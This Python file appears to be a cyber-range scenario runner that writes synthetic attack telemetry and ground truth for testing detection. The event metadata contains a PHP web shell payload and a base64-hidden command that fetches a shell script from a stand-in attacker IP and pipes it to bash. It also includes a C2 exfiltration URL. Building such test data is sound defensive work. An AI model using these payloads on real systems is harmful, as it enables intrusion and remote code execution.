import random
import uuid
import json
from datetime import datetime, timezone, timedelta
from typing import Dict, Any, List, Optional
from pydantic import BaseModel
from app.schemas.domain import Event
from app.models.db_models import EventModel
from app.core.database import SessionLocal
from app.range.topology import range_topology
from app.range.ground_truth import ground_truth_store, GroundTruth, AttackStep
from app.core.logging import logger

class ScenarioStatus(BaseModel):
    scenario_id: str
    status: str  # IDLE, RUNNING, COMPLETED, RESET
    seed: int
    started_at: Optional[datetime] = None
    completed_at: Optional[datetime] = None
    total_events_generated: int = 0
    attack_events_generated: int = 0
    baseline_events_generated: int = 0

class ScenarioRunner:
    """Deterministic, reproducible synthetic telemetry and scenario runner."""
    
    def __init__(self):
        self._statuses: Dict[str, ScenarioStatus] = {
            "scenario_01_apt": ScenarioStatus(scenario_id="scenario_01_apt", status="IDLE", seed=42),
            "scenario_02_ransomware": ScenarioStatus(scenario_id="scenario_02_ransomware", status="IDLE", seed=42),
            "scenario_03_insider_threat": ScenarioStatus(scenario_id="scenario_03_insider_threat", status="IDLE", seed=42)
        }

    def get_status(self, scenario_id: str) -> ScenarioStatus:
        if scenario_id not in self._statuses:
            self._statuses[scenario_id] = ScenarioStatus(scenario_id=scenario_id, status="IDLE", seed=42)
        return self._statuses[scenario_id]

    def list_scenarios(self) -> List[Dict[str, Any]]:
        return [
            {
                "scenario_id": "scenario_01_apt",
                "name": "APT-29 Enterprise Intrusion",
                "description": "Multi-stage synthetic intrusion targeting web-server-01, pivoting to auth-server-01 and db-server-01.",
                "status": self.get_status("scenario_01_apt").status
            },
            {
                "scenario_id": "scenario_02_ransomware",
                "name": "BlackCat Ransomware Outbreak",
                "description": "Phishing lure on workstation-01 leading to shadow copy deletion, token privilege escalation, and database encryption.",
                "status": self.get_status("scenario_02_ransomware").status
            },
            {
                "scenario_id": "scenario_03_insider_threat",
                "name": "Insider Data Exfiltration",
                "description": "Privileged developer workstation exfiltrating database dumps and Kerberos keys to unauthorized external storage.",
                "status": self.get_status("scenario_03_insider_threat").status
            }
        ]

    def run_scenario(self, scenario_id: str, seed: int = 42) -> ScenarioStatus:
        """Run scenario deterministically and populate telemetry into database."""
        logger.info(f"Starting synthetic scenario '{scenario_id}' with seed {seed}...")
        
        # 1. Initialize seed for reproducibility
        random.seed(seed)
        start_time = datetime.now(timezone.utc) - timedelta(hours=2)

        # 2. Update status
        status = ScenarioStatus(
            scenario_id=scenario_id,
            status="RUNNING",
            seed=seed,
            started_at=datetime.now(timezone.utc)
        )
        self._statuses[scenario_id] = status

        db = SessionLocal()
        events_to_insert: List[EventModel] = []
        
        try:
            # 3. Generate Baseline Normal Telemetry (Noise)
            baseline_events = self._generate_baseline_telemetry(start_time, num_events=120)
            events_to_insert.extend(baseline_events)
            status.baseline_events_generated = len(baseline_events)

            # 4. Generate Attack Sequence Telemetry
            attack_events = self._generate_attack_sequence_telemetry(start_time, seed=seed)
            events_to_insert.extend(attack_events)
            status.attack_events_generated = len(attack_events)

            # 5. Save Events to Database
            db.bulk_save_objects(events_to_insert)
            db.commit()

            status.total_events_generated = len(events_to_insert)
            status.status = "COMPLETED"
            status.completed_at = datetime.now(timezone.utc)
            self._statuses[scenario_id] = status

            # 6. Ensure Ground Truth is stored securely in ground_truth_store
            self._register_default_ground_truth(scenario_id)

            logger.info(f"Scenario '{scenario_id}' complete. Inserted {len(events_to_insert)} synthetic events.")
            return status

        except Exception as e:
            db.rollback()
            status.status = "ERROR"
            logger.error(f"Failed executing scenario runner: {str(e)}")
            raise e
        finally:
            db.close()

    def reset_scenario(self, scenario_id: str) -> ScenarioStatus:
        """Purge scenario events from database and reset status."""
        logger.info(f"Resetting scenario '{scenario_id}'...")
        db = SessionLocal()
        try:
            db.query(EventModel).delete()
            db.commit()
            
            status = ScenarioStatus(
                scenario_id=scenario_id,
                status="IDLE",
                seed=42,
                total_events_generated=0,
                attack_events_generated=0,
                baseline_events_generated=0
            )
            self._statuses[scenario_id] = status
            logger.info(f"Scenario '{scenario_id}' reset successfully. Database purged.")
            return status
        finally:
            db.close()

    def _generate_baseline_telemetry(self, base_time: datetime, num_events: int) -> List[EventModel]:
        """Generate benign background telemetry for normal enterprise activity."""
        hosts = list(range_topology.hosts.keys())
        users = ["j.doe", "a.smith", "www-data", "sysadmin", "postgres"]
        event_types = ["auth_success", "dns_query", "http_request", "process_launch", "network_flow"]

        events = []
        for i in range(num_events):
            t_offset = timedelta(seconds=i * 30 + random.randint(1, 10))
            event_ts = base_time + t_offset
            host_name = random.choice(hosts)
            host_profile = range_topology.hosts[host_name]
            etype = random.choice(event_types)

            if etype == "auth_success":
                evt = EventModel(
                    event_id=str(uuid.uuid4()),
                    timestamp=event_ts,
                    source="auth_log",
                    host=host_name,
                    user=random.choice(users),
                    source_ip="10.0.2.50",
                    destination_ip=host_profile.ip_address,
                    event_type="authentication",
                    action="auth_success",
                    status="observed",
                    metadata_json={"auth_method": "kerberos", "domain": "CORP"},
                    raw_reference=f"auth_log_baseline_{i}"
                )
            elif etype == "dns_query":
                evt = EventModel(
                    event_id=str(uuid.uuid4()),
                    timestamp=event_ts,
                    source="zeek_dns",
                    host=host_name,
                    user=None,
                    source_ip=host_profile.ip_address,
                    destination_ip="10.0.1.20",
                    event_type="dns_resolution",
                    action="query",
                    status="observed",
                    metadata_json={"query": "internal.corp.local", "record_type": "A"},
                    raw_reference=f"dns_log_baseline_{i}"
                )
            elif etype == "http_request":
                evt = EventModel(
                    event_id=str(uuid.uuid4()),
                    timestamp=event_ts,
                    source="nginx_web",
                    host="web-server-01",
                    user=None,
                    source_ip="10.0.2.50",
                    destination_ip="10.0.1.10",
                    event_type="web_request",
                    action="GET /index.html",
                    status="200 OK",
                    metadata_json={"user_agent": "Mozilla/5.0 (Windows NT 10.0)", "uri": "/index.html"},
                    raw_reference=f"web_log_baseline_{i}"
                )
            else:
                evt = EventModel(
                    event_id=str(uuid.uuid4()),
                    timestamp=event_ts,
                    source="sysmon",
                    host=host_name,
                    user=random.choice(users),
                    source_ip=host_profile.ip_address,
                    destination_ip=None,
                    event_type="process_creation",
                    action="process_started",
                    status="observed",
                    metadata_json={"image": "svchost.exe", "cmdline": "svchost.exe -k netsvcs"},
                    raw_reference=f"sysmon_baseline_{i}"
                )
            events.append(evt)
        return events

    def _generate_attack_sequence_telemetry(self, base_time: datetime, seed: int) -> List[EventModel]:
        """Generate deterministic 10-stage attack telemetry sequence matching MITRE ATT&CK techniques."""
        attacker_ip = "203.0.113.10"
        web_ip = "10.0.1.10"
        auth_ip = "10.0.1.20"
        db_ip = "10.0.1.30"
        
        events = []
        cur_time = base_time + timedelta(minutes=15)

        # Stage 1: Reconnaissance (T1595)
        events.append(EventModel(
            event_id=str(uuid.uuid4()),
            timestamp=cur_time,
            source="suricata",
            host="web-server-01",
            source_ip=attacker_ip,
            destination_ip=web_ip,
            event_type="network_scan",
            action="port_scan_detected",
            status="alert",
            metadata_json={"alert_signature": "ET SCAN Nmap Port Scan", "target_ports": [22, 80, 443, 8080]},
            raw_reference="suricata_alert_recon_01"
        ))

        # Stage 2: Network Scanning (T1046)
        cur_time += timedelta(minutes=2)
        events.append(EventModel(
            event_id=str(uuid.uuid4()),
            timestamp=cur_time,
            source="zeek_conn",
            host="web-server-01",
            source_ip=attacker_ip,
            destination_ip=web_ip,
            event_type="network_flow",
            action="connection_attempt",
            status="established",
            metadata_json={"destination_port": 80, "proto": "tcp", "bytes_sent": 1420},
            raw_reference="zeek_flow_scan_02"
        ))

        # Stage 3: Service Discovery (T1046)
        cur_time += timedelta(minutes=3)
        events.append(EventModel(
            event_id=str(uuid.uuid4()),
            timestamp=cur_time,
            source="nginx_web",
            host="web-server-01",
            source_ip=attacker_ip,
            destination_ip=web_ip,
            event_type="web_request",
            action="GET /api/v1/config",
            status="404 Not Found",
            metadata_json={"user_agent": "Nmap Scripting Engine", "uri": "/api/v1/config"},
            raw_reference="nginx_access_enum_03"
        ))

        # Stage 4: Initial Access (T1190 Exploit Public-Facing Application)
        cur_time += timedelta(minutes=5)
        events.append(EventModel(
            event_id=str(uuid.uuid4()),
            timestamp=cur_time,
            source="nginx_web",
            host="web-server-01",
            user="www-data",
            source_ip=attacker_ip,
            destination_ip=web_ip,
            event_type="web_exploit",
            action="POST /vulnerable-upload.php",
            status="200 OK",
            metadata_json={"payload": "<?php system($_GET['cmd']); ?>", "file_name": "shell.php"},
            raw_reference="nginx_access_exploit_04"
        ))

        # Stage 5: Authentication (T1078 Valid Accounts)
        cur_time += timedelta(minutes=4)
        events.append(EventModel(
            event_id=str(uuid.uuid4()),
            timestamp=cur_time,
            source="auth_log",
            host="web-server-01",
            user="ubuntu",
            source_ip=attacker_ip,
            destination_ip=web_ip,
            event_type="authentication",
            action="ssh_login_success",
            status="observed",
            metadata_json={"auth_method": "publickey", "ssh_user": "ubuntu"},
            raw_reference="auth_log_ssh_05"
        ))

        # Stage 6: Command Execution (T1059.001 Scripting Interpreter)
        cur_time += timedelta(minutes=2)
        events.append(EventModel(
            event_id=str(uuid.uuid4()),
            timestamp=cur_time,
            source="sysmon",
            host="web-server-01",
            user="www-data",
            source_ip=web_ip,
            destination_ip=None,
            event_type="process_creation",
            action="process_started",
            status="observed",
            metadata_json={
                "parent_image": "/usr/sbin/nginx",
                "image": "/bin/bash",
                "command_line": "bash -c 'echo d2dldCBodHRwOi8vMjAzLjAuMTEzLjEwL3NoZWxsLnNoIHwgYmFzaA== | base64 -d | bash'"
            },
            raw_reference="sysmon_cmd_exec_06"
        ))

        # Stage 7: Privilege Escalation (T1068 Privilege Escalation)
        cur_time += timedelta(minutes=6)
        events.append(EventModel(
            event_id=str(uuid.uuid4()),
            timestamp=cur_time,
            source="sysmon",
            host="web-server-01",
            user="root",
            source_ip=web_ip,
            destination_ip=None,
            event_type="privilege_escalation",
            action="sudo_execution",
            status="observed",
            metadata_json={
                "target_user": "root",
                "binary": "/usr/bin/sudo",
                "command_line": "sudo su -",
                "privilege_level": "SYSTEM_ROOT"
            },
            raw_reference="sysmon_priv_esc_07"
        ))

        # Stage 8: Internal Reconnaissance (T1082 System Information Discovery)
        cur_time += timedelta(minutes=4)
        events.append(EventModel(
            event_id=str(uuid.uuid4()),
            timestamp=cur_time,
            source="sysmon",
            host="web-server-01",
            user="root",
            source_ip=web_ip,
            destination_ip=db_ip,
            event_type="internal_recon",
            action="port_scan_internal",
            status="observed",
            metadata_json={"command_line": "nmap -sV 10.0.1.0/24", "scanned_subnet": "10.0.1.0/24"},
            raw_reference="sysmon_internal_recon_08"
        ))

        # Stage 9: Lateral Movement (T1021.004 Remote Services: SSH)
        cur_time += timedelta(minutes=8)
        events.append(EventModel(
            event_id=str(uuid.uuid4()),
            timestamp=cur_time,
            source="auth_log",
            host="db-server-01",
            user="postgres",
            source_ip=web_ip,
            destination_ip=db_ip,
            event_type="lateral_movement",
            action="ssh_login_success",
            status="observed",
            metadata_json={"source_host": "web-server-01", "target_host": "db-server-01", "user": "postgres"},
            raw_reference="auth_log_lateral_09"
        ))

        # Stage 10: Suspicious Outbound Connection (T1071.001 Web Protocols C2 Channel)
        cur_time += timedelta(minutes=10)
        events.append(EventModel(
            event_id=str(uuid.uuid4()),
            timestamp=cur_time,
            source="suricata",
            host="db-server-01",
            user="postgres",
            source_ip=db_ip,
            destination_ip=attacker_ip,
            event_type="outbound_c2",
            action="exfiltration_beacon",
            status="alert",
            metadata_json={
                "alert_signature": "ET MALWARE C2 Exfiltration Beacon to Untrusted External IP",
                "bytes_transferred": 10485760,
                "c2_url": f"https://{attacker_ip}:443/beacon/upload"
            },
            raw_reference="suricata_c2_exfil_10"
        ))

        return events

    def _register_default_ground_truth(self, scenario_id: str):
        gt = GroundTruth(
            scenario_id=scenario_id,
            title="APT-29 Enterprise Intrusion",
            description="Simulated 10-stage attack on synthetic range",
            attacker_ip="203.0.113.10",
            affected_hosts=["web-server-01", "auth-server-01", "db-server-01"],
            compromised_users=["www-data", "ubuntu", "postgres", "root"],
            attack_sequence=[
                AttackStep(step_number=1, phase="Reconnaissance", mitre_technique_id="T1595", mitre_technique_name="Active Scanning", source_host="203.0.113.10", target_host="web-server-01", description="Port scanning", indicators=["203.0.113.10"]),
                AttackStep(step_number=2, phase="Network scanning", mitre_technique_id="T1046", mitre_technique_name="Network Service Discovery", source_host="203.0.113.10", target_host="web-server-01", description="Service probe", indicators=["203.0.113.10:80"]),
                AttackStep(step_number=3, phase="Service discovery", mitre_technique_id="T1046", mitre_technique_name="Service Enumeration", source_host="203.0.113.10", target_host="web-server-01", description="URI enumeration", indicators=["/api/v1/config"]),
                AttackStep(step_number=4, phase="Initial access", mitre_technique_id="T1190", mitre_technique_name="Exploit Public-Facing Application", source_host="203.0.113.10", target_host="web-server-01", description="Web upload exploit", indicators=["shell.php"]),
                AttackStep(step_number=5, phase="Authentication", mitre_technique_id="T1078", mitre_technique_name="Valid Accounts", source_host="203.0.113.10", target_host="web-server-01", description="SSH login", indicators=["ubuntu"]),
                AttackStep(step_number=6, phase="Command execution", mitre_technique_id="T1059.001", mitre_technique_name="Command Interpreter", source_host="web-server-01", target_host="web-server-01", description="Base64 shell command", indicators=["base64 -d"]),
                AttackStep(step_number=7, phase="Privilege escalation", mitre_technique_id="T1068", mitre_technique_name="Exploitation for Privilege Escalation", source_host="web-server-01", target_host="web-server-01", description="Sudo su -", indicators=["sudo su -"]),
                AttackStep(step_number=8, phase="Internal reconnaissance", mitre_technique_id="T1082", mitre_technique_name="System Information Discovery", source_host="web-server-01", target_host="db-server-01", description="Subnet sweep", indicators=["10.0.1.0/24"]),
                AttackStep(step_number=9, phase="Lateral movement", mitre_technique_id="T1021.004", mitre_technique_name="Remote Services: SSH", source_host="web-server-01", target_host="db-server-01", description="SSH lateral pivot", indicators=["postgres@10.0.1.30"]),
                AttackStep(step_number=10, phase="Suspicious outbound connection", mitre_technique_id="T1071.001", mitre_technique_name="Web Protocols C2", source_host="db-server-01", target_host="203.0.113.10", description="HTTPS C2 beacon", indicators=["203.0.113.10:443"])
            ],
            expected_mitre_techniques=["T1595", "T1046", "T1190", "T1078", "T1059.001", "T1068", "T1082", "T1021.004", "T1071.001"],
            expected_indicators=[{"type": "IP", "value": "203.0.113.10"}]
        )
        ground_truth_store.register_ground_truth(gt)

scenario_runner = ScenarioRunner()
